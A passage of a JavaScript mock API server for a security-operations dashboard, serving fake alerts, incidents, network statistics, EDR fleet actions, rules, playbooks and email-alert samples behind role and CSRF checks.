  return { result: { columns, rows: rows.slice(0, limit), matched, truncated, ...(span ? { series_span_secs: span } : {}) } };
}

export function createMock({ root = path.resolve(HERE, '../../ui'), now } = {}) {
  const st = sampleState(now);
  const sessions = new Map(); // cookie value -> {username, role, csrf}

  async function handle(req, res) {
    const url = new URL(req.url, 'http://x');
    const p = url.pathname;
    const send = (code, body, headers = {}) => {
      if (code === 204) { res.writeHead(204, headers); return res.end(); }
      res.writeHead(code, { 'Content-Type': 'application/json', ...headers });
      return res.end(JSON.stringify(body));
    };
    if (!p.startsWith('/api/')) return serveStatic(root, p, res);

    const chunks = [];
    for await (const c of req) chunks.push(c);
    const raw = Buffer.concat(chunks);
    const ctype = req.headers['content-type'] || '';
    let body = {};
    if (ctype.includes('json') && raw.length) { try { body = JSON.parse(raw.toString()); } catch { return send(400, { error: 'The body is not valid JSON.' }); } }
    const method = req.method;
    const Q = Object.fromEntries(url.searchParams);

    if (p === '/api/login' && method === 'POST') {
      const role = ['admin', 'analyst', 'viewer'].includes(body.username) ? body.username : null;
      if (!role || body.password !== 'mock') return send(401, { error: 'The username or password is wrong.' });
      const id = `mock-${role}`;
      const me = { username: body.username, role, csrf: `csrf-${role}` };
      sessions.set(id, me);
      return send(200, me, { 'Set-Cookie': `soc_session=${id}; Path=/; HttpOnly; SameSite=Strict` });
    }
    if (p === '/api/ingest') return send(200, { accepted: Array.isArray(body) ? body.length : 1 });
    // Canary URLs answer anyone, with a pixel (docs/API.md "Deception").
    if (p.startsWith('/api/deception/t/') && method === 'GET') { res.writeHead(200, { 'Content-Type': 'image/gif' }); return res.end(Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAICRAEAOw==', 'base64')); }
    // Installer downloads need no session (the host has none); the page shows the SHA-256.
    let m;
    if ((m = /^\/api\/agent\/installers\/([^/]+)$/.exec(p))) {
      const f = st.installers.find((x) => x.name === decodeURIComponent(m[1]));
      if (!f) return send(404, { error: 'installer not found' });
      res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': `attachment; filename="${f.name}"`, 'x-sha256': f.sha256 });
      return res.end('mock installer');
    }

    const cookie = /soc_session=([^;]+)/.exec(req.headers.cookie || '');
    const me = cookie && (sessions.get(cookie[1]) || (cookie[1].startsWith('mock-') ? (() => { const r = cookie[1].slice(5); const m = { username: r, role: r, csrf: `csrf-${r}` }; sessions.set(cookie[1], m); return m; })() : null));
    if (!me) return send(401, { error: 'Sign in first.' });
    if (method !== 'GET' && req.headers['x-csrf-token'] !== me.csrf) return send(403, { error: 'The CSRF token is missing or wrong.' });
    const admin = () => (me.role === 'admin' ? null : send(403, { error: 'Only administrators can do this.' }));
    const analyst = () => (me.role !== 'viewer' ? null : send(403, { error: 'Viewers cannot change this.' }));
    const audit = (action, target, detail = '') => st.audit.unshift({ time: iso(Date.now()), user: me.username, action, target, detail });
    if (p.startsWith('/api/analyst/')) return analystRoutes({ st, p, method, Q, body, send, res, me, audit });

    const xr = xdrRoutes({ st, p, method, Q, send, res, analyst, audit });
    if (xr !== false) return xr;

    // Geolocation (docs/API.md "Geolocation"), in mock-geo.mjs.
    if (geoRoute({ p, method, Q, raw, ctype, send, admin, audit, st })) return;

    // Patching (docs/API.md "Updates"), in mock-updates.mjs.
    if (p.startsWith('/api/updates/')) {
      const r = updatesRoutes({ st, p, method, Q, body, send, admin, audit });
      if (r !== false) return r;
    }

    // Network analysis (docs/API.md "Network").
    if (p.startsWith('/api/network/') || /^\/api\/alerts\/0190a000-0000-7000-8000-00000000700\d$/.test(p)) {
      const net = (st.net ||= networkSample(st.now));
      if (p === '/api/network/summary') {
        const k = { '-1h': [12, 300, 1 / 24], '-24h': [24, 3600, 1], '-7d': [28, 21600, 7] }[Q.from || '-24h'] || [24, 3600, 1];
        const points = Array.from({ length: k[0] }, (_, i) => ({ t: iso(st.now - (k[0] - 1 - i) * k[1] * 1000), bytes_out: Math.round((4e6 + 2.5e6 * Math.sin(i / 3) + (i % 5) * 4e5) * k[1] / 3600), bytes_in: Math.round((19e6 + 8e6 * Math.cos(i / 4) + (i % 3) * 1e6) * k[1] / 3600) }));
        const sum = (key) => points.reduce((a, x) => a + x[key], 0);
        return send(200, {
          totals: { conns: Math.round(48210 * k[2]), bytes: sum('bytes_out') + sum('bytes_in'), assets: net.assets.length, new_assets: net.assets.filter((a) => a.new).length, beacons: net.beacons.length, findings: net.alerts.length },
          top_talkers: net.assets.slice(0, 5).map((a, i) => ({ ip: a.ip, bytes_out: Math.round(sum('bytes_out') / (i + 2)), bytes_in: Math.round(sum('bytes_in') / (i + 1.5)), conns: Math.round(9000 * k[2] / (i + 1)) })),
          protocols: [['tls', 21000], ['dns', 15200], ['http', 5200], ['ssh', 3100], ['dhcp', 640], ['ntp', 420]].map(([protocol, c]) => ({ protocol, conns: Math.round(c * k[2]), bytes: Math.round(c * k[2] * 9100) })),
          bytes: { span_secs: k[1], points },
          top_dns: [['api.homeassistant.example', 4120], ['updates.synology.example', 2210], ['pool.ntp.example', 1380], ['cdn.update-check.example', 960], ['a1b2c3d4e5f60718293a4b5c6d7e8f90.tunnel.example', 410]].map(([name, count]) => ({ name, count: Math.round(count * k[2]) })),
          top_tls: [['api.homeassistant.example', 3900], ['cdn.update-check.example', 1500], ['mirror.debian.example', 820], ['telemetry.vendor.example', 301]].map(([name, count]) => ({ name, count: Math.round(count * k[2]) })),
        });
      }
      if (p === '/api/network/assets') {
        const q = (Q.q || '').toLowerCase();
        const l = net.assets.filter((a) => (Q.new !== '1' || a.new) && (!q || [a.mac, a.ip, ...a.ips, a.hostname, a.vendor].join(' ').toLowerCase().includes(q)));
        return send(200, l.slice(0, Math.min(Number(Q.limit) || 500, 5000)));
      }
      if ((m = /^\/api\/network\/assets\/(.+)$/.exec(p))) {
        const id = decodeURIComponent(m[1]);
        const a = net.assets.find((x) => x.id === id);
        if (!a) return send(404, { error: 'No such asset.' });
        return send(200, { asset: a, alerts: net.alerts.filter((x) => x.entities.some((e) => a.ips.includes(e.value))), conns: net.conns.filter((e) => a.ips.includes(e.src_ip) || a.ips.includes(e.dst_ip)).slice(0, 50) });
      }
      if (p === '/api/network/beacons') return send(200, net.beacons.filter((b) => b.score >= (Number(Q.min_score) || 0)).slice(0, Number(Q.limit) || 200));
      if (p === '/api/network/findings') return send(200, net.alerts.slice(0, Math.min(Number(Q.limit) || 100, 1000)));
      if (p === '/api/network/flow') {
        const id = Q.id || '';
        const f = net.flows[id];
        if (!f) return send(200, { community_id: id, conns: [], records: [], endpoint: [], alerts: [], pcap: { available: false, reason: 'no packets are stored for this flow' } });
        const { alert_ids, ...flow } = f;
        return send(200, { community_id: id, ...flow, alerts: net.alerts.filter((a) => alert_ids.includes(a.id)) });
      }
      if (p === '/api/network/pcap') {
        if (analyst()) return;
        if (!raw.length) return send(400, { error: 'The upload has no file.' });
        audit('network.pcap', 'upload', `${raw.length} bytes`);
        return send(200, { packets: 1842, flows: 63, events: 311, skipped: 4 });
      }
      const na = /^\/api\/alerts\/([^/]+)$/.exec(p) && net.alerts.find((x) => x.id === p.split('/')[3]);
      if (na) return send(200, { alert: na, events: [] });
      return send(404, { error: `No route for ${method} ${p}.` });
    }

    if (p === '/api/logout') return send(204);
    if (p === '/api/me') return send(200, me);
    if (p === '/api/search' && method === 'POST') {
      const r = runQuery(st, String(body.query ?? ''), body.limit || 500);
      return r.error ? send(400, { error: r.error.error, at: r.error.at }) : send(200, r.result);
    }
    if ((m = /^\/api\/events\/(.+)$/.exec(p))) { const e = st.events.find((x) => x.id === decodeURIComponent(m[1])); return e ? send(200, e) : send(404, { error: 'No such event.' }); }
    if (p === '/api/fields') {
      const names = ['host', 'kind', 'source', 'user', 'src_ip', 'action', 'severity'];
      return send(200, names.map((n) => {
        const c = new Map();
        for (const e of st.events) if (e[n]) c.set(e[n], (c.get(e[n]) || 0) + 1);
        return { name: n, count: [...c.values()].reduce((a, b) => a + b, 0), top: [...c.entries()].sort((a, b) => b[1] - a[1]).slice(0, 5).map(([value, count]) => ({ value, count })) };
      }));
    }
    if (p === '/api/saved') {
      if (method === 'GET') return send(200, st.saved);
      const s = { id: `s${st.nextId++}`, name: body.name, query: body.query, range: body.range };
      st.saved.push(s); return send(200, s);
    }
    if ((m = /^\/api\/saved\/(.+)$/.exec(p)) && method === 'DELETE') { st.saved = st.saved.filter((s) => s.id !== m[1]); return send(204); }

    if (p === '/api/overview') {
      const open = st.incidents.filter((i) => !i.status.startsWith('closed'));
      const by = {};
      for (const i of open) by[i.severity] = (by[i.severity] || 0) + 1;
      const bySource = new Map();
      for (const e of st.events) bySource.set(e.source, (bySource.get(e.source) || 0) + 1);
      return send(200, {
        ingest: { per_minute: st.perMinute, by_source: [...bySource.entries()].map(([source, count]) => ({ source, count: count * 600 })) },
        incidents: { open_by_severity: by, overdue: open.filter((i) => new Date(i.due) < Date.now()).length, mtta_minutes: 14.5, mttr_minutes: 212 },
        top_entities: riskList(st).slice(0, 6).map(({ entity, score }) => ({ entity, score })),
        recent_alerts: st.alerts.slice(0, 5), storage: { days: 30, events: 1260000, bytes: 3.1e9 },
      });
    }

    if (p === '/api/alerts') {
      let a = st.alerts.filter((x) => (!Q.severity || x.severity === Q.severity) && (!Q.rule || x.rule_id.includes(Q.rule)) && (!Q.status || x.status === Q.status) && (!Q.entity || x.entities.some((e) => `${e.kind}:${e.value}` === Q.entity)));
      return send(200, a.slice(0, Number(Q.limit) || 100));
    }
    if ((m = /^\/api\/alerts\/([^/]+)$/.exec(p))) {
      const a = st.alerts.find((x) => x.id === m[1]);
      return a ? send(200, { alert: a, events: st.events.filter((e) => a.event_ids.includes(e.id)) }) : send(404, { error: 'No such alert.' });
    }

    if (p === '/api/incidents' && method === 'GET') {
      let l = st.incidents.filter((i) => (Q.status === 'all' ? true : Q.status === 'closed' ? i.status.startsWith('closed') : !i.status.startsWith('closed')) && (!Q.severity || i.severity === Q.severity) && (!Q.assignee || i.assignee === Q.assignee));
      return send(200, l.map((i) => ({ ...i, overdue: !i.status.startsWith('closed') && new Date(i.due) < Date.now() })));
    }
    if ((m = /^\/api\/incidents\/([^/]+)(?:\/(notes|attach))?$/.exec(p))) {
      const inc = st.incidents.find((i) => i.id === m[1]);
      if (!inc) return send(404, { error: 'No such incident.' });
      const tl = (st.timelines[inc.id] ||= []);
      const entry = (kind, text, data = null) => { const e = { id: `t${st.nextId++}`, time: iso(Date.now()), author: me.username, kind, text, data }; tl.push(e); return e; };
      if (!m[2] && method === 'GET') return send(200, { incident: inc, alerts: inc.alert_ids.map((a) => st.alerts.find((x) => x.id === a)), timeline: tl, graph: st.graphFor(inc) });
      if (analyst()) return;
      if (!m[2] && method === 'PATCH') {
        for (const k of ['status', 'assignee', 'severity', 'title', 'tags', 'restricted']) {
          if (k in body && body[k] !== inc[k]) {
            entry(k === 'status' ? 'status' : k === 'assignee' ? 'assign' : 'action', `${k} changed from ${inc[k] ?? 'none'} to ${body[k] || 'none'}`);
            inc[k] = body[k] === '' && k === 'assignee' ? undefined : body[k];
          }
        }
        if (inc.status.startsWith('closed') && !inc.closed) inc.closed = iso(Date.now());
        audit('incident.update', `INC-${inc.number}`, Object.keys(body).join(', '));
        return send(200, inc);
      }
      if (m[2] === 'notes' && method === 'POST') { if (!body.text) return send(400, { error: 'The note is empty.' }); return send(200, entry('note', body.text)); }
      if (m[2] === 'attach' && method === 'POST') {
        const r = runQuery(st, body.query || '');
        if (r.error) return send(400, { error: r.error.error, at: r.error.at });
        return send(200, entry('attachment', `Attached query result: ${body.query}`, r.result));
      }
    }
    if (p === '/api/kpis') return send(200, { mtta_minutes: 14.5, mttr_minutes: 212, closed_by_outcome: { true_positive: 9, false_positive: 14, benign: 6 }, opened_per_day: Array.from({ length: Number(Q.days) || 30 }, (_, i) => ({ day: new Date(st.now - (29 - i) * 86400000).toISOString().slice(0, 10), count: 1 + (i % 4) })) });

    if (p === '/api/entities/risk') return send(200, riskList(st).slice(0, Number(Q.limit) || 50));
    if ((m = /^\/api\/entities\/(.+)$/.exec(p))) {
      const key = decodeURIComponent(m[1]);
      const [kind, ...v] = key.split(':'); const value = v.join(':');
      const alerts = st.alerts.filter((a) => a.entities.some((e) => e.kind === kind && e.value === value));
      if (!alerts.length) return send(404, { error: 'No such entity.' });
      const risk = riskList(st).find((r) => r.entity === key) || { score: 0 };
      const findings = alerts.filter((a) => a.risk).map((a) => ({ time: a.time, rule_id: a.rule_id, title: a.title, risk: a.risk, score: explained(st, a) ? 0 : a.risk, summary: a.summary, alert_id: a.id, explained: explained(st, a) }));
      const evs = st.events.filter((e) => [e.host, e.user, e.src_ip, e.dst_ip].includes(value));
      return send(200, {
        entity: key, score: risk.score, findings, first_seen: iso(st.now - 6 * 86400000), last_seen: evs[0] ? evs[0].time : iso(st.now),
        incidents: st.incidents.filter((i) => alerts.some((a) => a.incident_id === i.id)), alerts,
        intel: st.iocs.filter((i) => i.value === value),
        timeline: { per_hour: Array.from({ length: 24 }, (_, i) => ({ t: iso(st.now - (23 - i) * 3600000), count: evs.filter((e) => Math.floor((st.now - new Date(e.time)) / 3600000) === 23 - i).length * 3 + (i % 3) })), events: evs.slice(0, 15) },
      });
    }

    if (p === '/api/edr/tree') {
      const pr = st.tree.processes.find((x) => x.entity_id === Q.entity_id);
      if (!pr) return send(404, { error: 'No such process.' });
      return send(200, { entity_id: pr.entity_id, root: st.tree.root, processes: st.tree.processes, links: st.tree.links, truncated: false, graph: st.treeGraph(pr.entity_id) });
    }
    if (p === '/api/edr/storyline') {
      if (Q.alert) { const a = st.alerts.find((x) => x.id === Q.alert); return a ? send(200, st.storylineFor([a.id])) : send(404, { error: 'No such alert.' }); }
      const inc = st.incidents.find((x) => x.id === Q.incident);
      return inc ? send(200, st.storylineFor(inc.alert_ids)) : send(400, { error: 'give alert or incident' });
    }
    if (p === '/api/fleet/tokens') {
      if (admin()) return;
      if (method === 'GET') return send(200, [...st.tokens].reverse());
      const hours = body.hours ?? 24, uses = body.max_uses ?? 1;
      if (!body.label || !(hours >= 1 && hours <= 2160) || !(uses >= 1 && uses <= 10000)) return send(400, { error: 'A token needs a label, up to 2160 hours and up to 10000 uses.' });
      const t = { id: `tk${st.nextId++}`, label: body.label, created_by: me.username, created: iso(Date.now()), expires: iso(Date.now() + hours * 3600000), max_uses: uses, uses: 0, revoked: false, usable: true };
      st.tokens.push(t); audit('fleet.token.create', t.id, t.label);
      return send(201, { ...t, token: 'mock-' + Buffer.from(t.id).toString('hex') + 'f'.repeat(24) });
    }
    if ((m = /^\/api\/fleet\/tokens\/([^/]+)$/.exec(p)) && method === 'DELETE') {
      if (admin()) return;
      const t = st.tokens.find((x) => x.id === m[1]);
      if (!t) return send(404, { error: 'No such token.' });
      t.revoked = true; t.usable = false; audit('fleet.token.revoke', t.id);
      return send(200, t);
    }
    if (p === '/api/fleet/policy') {
      if (method === 'GET') return send(200, st.defaultPolicy);
      if (admin()) return;
      st.defaultPolicy = { ...st.defaultPolicy, policy: body.policy, updated: iso(Date.now()), author: me.username };
      return send(200, st.defaultPolicy);
    }
    if (p === '/api/fleet/installers') return send(200, { folder: 'agent-installers', installers: st.installers, trust: 'ca' });
    if (p === '/api/fleet/agents' && method === 'GET') return send(200, st.agents.filter((a) => !Q.host || a.hostname.toLowerCase() === Q.host.toLowerCase()));
    if (p === '/api/fleet/commands') return send(200, st.commands.filter((c) => !Q.agent || c.agent_id === Q.agent).slice(0, Math.min(Number(Q.limit) || 100, 1000)));
    if ((m = /^\/api\/fleet\/commands\/([^/]+)$/.exec(p))) { const c = st.commands.find((x) => x.id === m[1]); return c ? send(200, c) : send(404, { error: 'No such command.' }); }
    if ((m = /^\/api\/fleet\/files\/([0-9a-f]{64})$/.exec(p))) {
      if (analyst()) return;
      if (!st.commands.some((c) => c.file && c.file.sha256 === m[1])) return send(404, { error: 'No such file.' });
      res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': `attachment; filename="${m[1]}"` });
      return res.end('{"collected":"mock file"}');
    }
    if ((m = /^\/api\/fleet\/agents\/([^/]+)(?:\/(policy)|\/actions\/([a-z_]+))?$/.exec(p))) {
      const ag = st.agents.find((x) => x.id === m[1]);
      if (!ag) return send(404, { error: 'No such agent.' });
      const polView = () => ({ ...st.defaultPolicy, scope: ag.id });
      if (m[2]) {
        if (method === 'GET') return send(200, polView());
        if (admin()) return;
        return method === 'DELETE' ? send(204) : send(200, { ...polView(), is_override: true, policy: body.policy });
      }
      if (m[3]) {
        if (method !== 'POST') return send(405, { error: 'Use POST.' });
        if (analyst()) return;
        if (ag.revoked) return send(409, { error: 'The agent is revoked.' });
        const { incident_id: incId, ...args } = body;
        const need = { kill: ['pid', 'entity_id'], quarantine: ['path'], restore: ['quarantine_id'], collect_file: ['path'], yara_scan: ['paths'], live: ['command'], isolate: ['minutes'], release: [], triage: [], inventory: [] }[m[3]];
        if (!need) return send(400, { error: `Unknown action ${m[3]}.` });
        if (need.some((k) => args[k] === undefined || args[k] === '')) return send(400, { error: `${m[3]} needs ${need.join(', ')}.` });
        if (m[3] === 'live' && !st.defaultPolicy.policy.live.allowed.includes(args.command)) return send(400, { error: 'The policy does not allow that live command.' });
        const c = { id: uuid(st.nextId++), agent_id: ag.id, action: m[3], args, state: 'queued', author: me.username, incident_id: incId || null, created: iso(Date.now()), sent: null, finished: null, output: null, file: null };
        st.commands.unshift(c);
        audit(`fleet.${m[3]}`, ag.hostname, JSON.stringify(args));
        if (incId && st.timelines[incId]) st.timelines[incId].push({ id: `t${st.nextId++}`, time: iso(Date.now()), author: me.username, kind: 'action', text: `${m[3]} queued on ${ag.hostname}`, data: null });
        return send(201, c);
      }
      if (method === 'DELETE') { if (admin()) return; ag.revoked = true; ag.online = false; audit('fleet.agent.revoke', ag.hostname); return send(204); }
      if (method === 'GET') return send(200, { agent: ag, commands: st.commands.filter((c) => c.agent_id === ag.id).slice(0, 50), inventory: st.inventories[ag.id] || null, policy: polView() });
    }

    if (p === '/api/rules/test' && method === 'POST') {
      if (analyst()) return;
      const err = checkYaml(body.yaml);
      if (err) return send(400, err);
      return send(200, { hits: 7, sample: st.events.filter((e) => e.action === 'login_failure').slice(0, 3) });
    }
    if (p === '/api/rules') return send(200, st.rules);
    if ((m = /^\/api\/rules\/([^/]+)$/.exec(p))) {
      const r = st.rules.find((x) => x.id === m[1]);
      if (method === 'GET') return r ? send(200, { rule: r, yaml: r.yaml || st.yamlFor(r) }) : send(404, { error: 'No such rule.' });
      if (admin()) return;
      if (method === 'PUT') {
        const err = checkYaml(body.yaml);
        if (err) return send(400, err);
        const title = /^title:\s*(.+)$/m.exec(body.yaml);
        const nr = r || { id: m[1], kind: 'stream', severity: 'medium', risk: 20, techniques: [], enabled: true, source: 'custom', hits_24h: 0 };
        nr.title = title ? title[1] : m[1]; nr.yaml = body.yaml;
        if (!r) st.rules.push(nr);
        audit('rule.update', m[1]);
        return send(200, nr);
      }
      if (!r) return send(404, { error: 'No such rule.' });
      if (method === 'PATCH') { r.enabled = !!body.enabled; audit('rule.toggle', r.id, String(r.enabled)); return send(200, r); }
      if (method === 'DELETE') { if (r.source !== 'custom') return send(400, { error: 'Shipped rules cannot be deleted; disable them instead.' }); st.rules = st.rules.filter((x) => x !== r); return send(204); }
    }
    if (p === '/api/attack') return send(200, st.attack);

    if (p === '/api/playbooks') return send(200, st.playbooks.map(({ yaml, graph, ...s }) => s));
    if (p === '/api/runs') return send(200, st.runs.filter((r) => (!Q.playbook || r.playbook === Q.playbook) && (!Q.incident || r.incident === Q.incident)));
    if ((m = /^\/api\/runs\/([^/]+)\/approve$/.exec(p)) && method === 'POST') {
      if (analyst()) return;
      const r = st.runs.find((x) => x.id === m[1]);
      if (!r) return send(404, { error: 'No such run.' });
      r.status = body.approve ? 'done' : 'failed';
      for (const s of r.steps) if (s.status === 'waiting') s.status = body.approve ? 'done' : 'failed'; else if (s.status === 'pending') s.status = body.approve ? 'done' : 'skipped';
      audit('run.approve', r.id, String(body.approve));
      return send(200, r);
    }
    if ((m = /^\/api\/playbooks\/([^/]+)(\/run)?$/.exec(p))) {
      const pb = st.playbooks.find((x) => x.id === m[1]);
      if (m[2] && method === 'POST') {
        if (analyst()) return;
        if (!pb) return send(404, { error: 'No such playbook.' });
        const run = { id: uuid(st.nextId++), playbook: pb.id, incident: body.incident_id, status: body.dry_run ? 'done' : 'waiting_approval', steps: pb.graph.nodes.filter((n) => n.kind !== 'trigger').map((n, i) => ({ name: n.name, status: i === 0 ? 'done' : body.dry_run ? 'done' : 'pending', output: body.dry_run ? 'dry run: would run' : '' })) };
        st.runs.unshift(run);
        const tl = (st.timelines[body.incident_id] ||= []);
        tl.push({ id: `t${st.nextId++}`, time: iso(Date.now()), author: me.username, kind: 'playbook', text: `Playbook ${pb.name} ${body.dry_run ? 'dry run' : 'started'}`, data: { steps: run.steps } });
        return send(200, run);
      }
      if (method === 'GET') return pb ? send(200, { playbook: { id: pb.id, name: pb.name, trigger: pb.trigger, enabled: pb.enabled }, yaml: pb.yaml, graph: pb.graph }) : send(404, { error: 'No such playbook.' });
      if (method === 'PUT') {
        if (admin()) return;
        const cur = pb || { id: m[1], name: body.graph?.name || m[1], trigger: 'manual', enabled: true, runs_24h: 0, yaml: '' };
        if (body.graph) { cur.graph = { nodes: body.graph.nodes, edges: body.graph.edges }; if (body.graph.name) cur.name = body.graph.name; }
        if (body.yaml) cur.yaml = body.yaml;
        if (!pb) st.playbooks.push(cur);
        audit('playbook.update', cur.id);
        return send(200, { id: cur.id, name: cur.name });
      }
    }

    if (p === '/api/contain' || p.startsWith('/api/contain/')) {
      const r = containRoutes({ st, p, method, Q, body, send, analyst, audit, me });
      return r;
    }
    if (p.startsWith('/api/sigma/')) return sigmaRoutes({ st, p, method, Q, body, raw, send, admin, analyst, audit });
    if (p === '/api/deception' || p.startsWith('/api/deception/')) {
      const r = deceptionRoutes({ st, p, method, Q, body, send, res, admin, analyst, audit, me });
      if (r !== false) return r;
    }
    if (p.startsWith('/api/validation/')) return validationRoutes({ st, p, method, body, send, admin, analyst, audit, me });
    if (p.startsWith('/api/hunts/')) return huntRoutes({ st, p, method, Q, body, send, analyst, audit, me, res });
    if (p.startsWith('/api/noise/')) return noiseRoutes({ st, p, method, Q, body, send, admin, analyst, audit, me });
    if (p.startsWith('/api/intel/') && p !== '/api/intel/import' && p !== '/api/intel/feeds') {
      const r = intelRoutes({ st, p, method, Q, body, send, admin, analyst, audit, me });
      if (r !== false) return r;
    }
    if (p === '/api/intel/import' && method === 'POST') { if (analyst()) return; const n = raw.toString().split('\n').filter((l) => l.trim() && !l.startsWith('--') && !l.startsWith('Content-')).length; return send(200, { added: Math.max(n, 1), updated: 0, skipped: 0 }); }
    if (p === '/api/intel/feeds') return send(200, st.feeds);
    if (p === '/api/intel' && method === 'GET') {
      const q = (Q.q || '').toLowerCase();
      return send(200, st.iocs.filter((i) => (!Q.type || i.type === Q.type) && (!q || [i.value, i.source, ...i.tags].join(' ').toLowerCase().includes(q))).slice(0, Number(Q.limit) || 100));
    }
    if (p === '/api/intel' && method === 'POST') {
      if (analyst()) return;
      if (!body.value) return send(400, { error: 'The indicator needs a value.' });
      const i = { id: `ioc${st.nextId++}`, source: 'manual', first_seen: iso(Date.now()), last_seen: iso(Date.now()), hits: 0, tags: [], description: '', expires: null, ...body };
      st.iocs.unshift(i); return send(200, i);
    }
    if ((m = /^\/api\/intel\/([^/]+)$/.exec(p)) && method === 'DELETE') { if (analyst()) return; st.iocs = st.iocs.filter((i) => i.id !== m[1]); return send(204); }

    if (p === '/api/dashboards' && method === 'GET') return send(200, st.dashboards.map((d) => ({ id: d.id, name: d.name })));
    if ((m = /^\/api\/dashboards\/([^/]+)$/.exec(p))) {
      const d = st.dashboards.find((x) => x.id === m[1]);
      if (method === 'GET') return d ? send(200, d) : send(404, { error: 'No such dashboard.' });
      if (method === 'PUT') {
        if (analyst()) return;
        const nd = { id: m[1], name: body.name, panels: body.panels || [] };
        if (d) Object.assign(d, nd); else st.dashboards.push(nd);
        return send(200, nd);
      }
      if (method === 'DELETE') {
        if (analyst()) return;
        if (!d) return send(404, { error: 'No such dashboard.' });
        st.dashboards = st.dashboards.filter((x) => x !== d);
        audit('dashboard.delete', m[1]);
        return send(204);
      }
    }

    if (p === '/api/crown/sources') return send(200, crownSources(st.now));
    if (p === '/api/sources') return send(200, {
      listeners: [{ proto: 'syslog-udp', port: 514, events_1h: 5210, errors_1h: 0 }, { proto: 'syslog-tcp', port: 1514, events_1h: 880, errors_1h: 2 }, { proto: 'gelf-udp', port: 12201, events_1h: 3120, errors_1h: 0 }, { proto: 'http', port: 8443, events_1h: 140, errors_1h: 0 }],
      graylog: { url: 'http://10.0.10.62:9000', cursor: iso(st.now - 12000), last_pull: iso(st.now - 4000), lag_seconds: 12, events_1h: 9800, error: null },
      by_source: ['web1', 'gw', 'esxi1', 'ha', 'nas'].map((h, i) => ({ source: i % 2 ? 'syslog' : 'graylog', kind: ['sshd', 'unifi', 'esxi', 'homeassistant', 'sudo'][i], host: h, last_seen: iso(st.now - i * 40000), events_24h: 12000 - i * 1700 })),
      retention: { days: 30, partitions: st.partitions },
    });

    if (p === '/api/users' || /^\/api\/users\/[^/]+$/.test(p)) {
      if (admin()) return;
      const name = p.split('/')[3];
      if (p === '/api/users' && method === 'GET') return send(200, st.users);
      if (p === '/api/users' && method === 'POST') {
        if (st.users.some((u) => u.username === body.username)) return send(400, { error: 'That user already exists.' });
        const u = { username: body.username, role: body.role || 'viewer', created: iso(Date.now()) };
        st.users.push(u); audit('user.create', u.username, `role ${u.role}`); return send(200, u);
      }
      const u = st.users.find((x) => x.username === name);
      if (!u) return send(404, { error: 'No such user.' });
      if (method === 'PATCH') { if (body.role) u.role = body.role; audit('user.update', name, body.password ? 'password reset' : `role ${u.role}`); return send(200, u); }
      if (method === 'DELETE') { st.users = st.users.filter((x) => x !== u); audit('user.delete', name); return send(204); }
    }
    if (p === '/api/connectors' || /^\/api\/connectors\/[^/]+$/.test(p)) {
      if (admin()) return;
      if (p === '/api/connectors') return send(200, st.connectors);
      const c = st.connectors.find((x) => x.name === p.split('/')[3]);
      if (!c) return send(404, { error: 'No such connector.' });
      if (method === 'PUT') { Object.assign(c, { url: body.url ?? c.url, enabled: body.enabled ?? c.enabled }); if (body.secret) c.secret_set = true; audit('connector.update', c.name); return send(200, c); }
    }
    if (p === '/api/integrity' || p.startsWith('/api/integrity/')) return integrityRoutes({ st, p, method, Q, body, send, admin, audit });
    if (p === '/api/audit') { if (admin()) return; return send(200, st.audit.slice(0, Number(Q.limit) || 100)); }
    if (p.startsWith('/api/notify/')) {
      const r = notifyRoutes({ st, p, method, Q, body, send, admin, audit, me });
      if (r !== false) return r;
    }

    return send(404, { error: `No route for ${method} ${p}.` });
  }

  const server = http.createServer((req, res) => { handle(req, res).catch((e) => { console.error('mock error', req.method, req.url, e.message); if (res.headersSent) return; res.writeHead(500, { 'Content-Type': 'application/json' }); res.end(JSON.stringify({ error: String(e.message || e) })); }); });
  return {
    server, state: st,
    listen: (port = 0) => new Promise((ok) => server.listen(port, '127.0.0.1', () => ok(`http://127.0.0.1:${server.address().port}`))),
    close: () => new Promise((ok) => { server.closeAllConnections?.(); server.close(ok); }),
  };
}

// Email alerting (docs/API.md "Notifications"): settings, delivery log, mutes and "email me".
function notifySample(now) {
  const t = (s) => iso(now - s * 1000);
  const mute = { id: '0190c000-0000-7000-8000-000000000001', created: t(600), created_by: 'admin', reason: 'testing the canary rules on lab1', scope: { hosts: ['lab1'], rules: [], tags: [], entities: [] }, scope_text: 'hosts lab1', expires: iso(now + 3000 * 1000), ended: null, ended_by: null, send_to: null, summary: true, held: 2, active: true };
  const log = [
    ['0190c000-0000-7000-8000-000000000101', 30, 'incident', '[airgap-secops] CRITICAL Ransomware behaviour on nas (nas)', 'sent', 1, null, 1, null],
    ['0190c000-0000-7000-8000-000000000102', 400, 'summary', '[airgap-secops] HIGH 50 alerts in 4 groups, 1 incident', 'sent', 1, null, 50, null],
    ['0190c000-0000-7000-8000-000000000103', 500, 'incident', '[airgap-secops] HIGH Canary file touched (lab1)', 'muted', 0, null, 1, 'muted (testing the canary rules on lab1, by admin)'],
    ['0190c000-0000-7000-8000-000000000104', 600, 'tamper', '[airgap-secops] HIGH Email alerting changed by admin: mute set', 'sent', 1, null, 0, 'tamper notice, never muted'],
    ['0190c000-0000-7000-8000-000000000105', 3600, 'test', '[airgap-secops] Test email', 'failed', 8, 'STARTTLS is not supported on this server', 0, 'test by admin'],
  ].map(([id, ago, kind, subject, status, attempts, error, items, note]) => ({ id, created: t(ago), kind, subject, recipients: ['alice@example.org'], status, attempts, error, sent: status === 'sent' ? t(ago - 2) : null, incident_id: kind === 'incident' ? '0190a000-0000-7000-8000-000000000101' : null, items, mute_id: status === 'muted' ? mute.id : null, note }));
  return {
    enabled: true, delivery: true, base_url: 'https://secops.example',
    smtp: { host: 'smtp.gmail.com', port: 587, security: 'starttls', username: 'secops@example.org', password: 'set', from: 'airgap-secops <secops@example.org>', ca_file: null },
    mute_default_minutes: 60, mute_max_minutes: 1440,
    settings: {
      recipients: ['alice@example.org'], critical_recipients: ['oncall@example.org'],
